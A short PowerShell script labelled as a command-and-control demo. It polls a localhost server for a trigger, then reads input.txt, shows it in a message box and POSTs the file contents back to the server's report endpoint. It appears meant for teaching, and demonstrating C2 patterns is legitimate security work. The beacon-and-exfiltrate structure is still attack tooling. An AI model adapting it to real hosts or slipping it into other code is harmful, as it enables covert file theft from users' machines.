Add-Type -AssemblyName System.Windows.Forms

$response = Invoke-WebRequest -UseBasicParsing -Uri "http://localhost:8080/trigger"
$value = $response.Content
$isRunning = $true

#Automatically runs every 10 seconds
while ($isRunning) {
    # Triggers only if the webserver provides corresponding result
    if ($value -eq "0") {    
        # This reads the input.txt directly from desktop 
        # $desktopPath = [Environment]::GetFolderPath("Desktop")
        # $filePath = Join-Path $desktopPath "input.txt"
        # $content = Get-Content -Path $filePath -Raw

        # This reads from the current directory
        $basePath = (Get-Location).Path
        $filePath = Join-Path $basePath "input.txt"
        $content = Get-Content $filePath -Raw

        # Example script executed
        # The example could stop here if harmful script 
        # would execute without data collection
        # This script will open a MessageBox
        # With the content of the input.txt
        Write-Host "Trigger activated"
        [System.Windows.Forms.MessageBox]::Show(
            "C2 Demo",
            $content
        )
        
        # For demonstration purposes only:
        # I send back a http post request to the server
        $uri = "http://localhost:8080/report"
        $body = @{
            content = $content
        } | ConvertTo-Json

        Invoke-RestMethod `
            -Uri $uri `
            -Method Post `
            -Body $body `
            -ContentType "application/json"

        # Deactivate loop
        $isRunning = $false
    }
    Start-Sleep -Seconds 10
}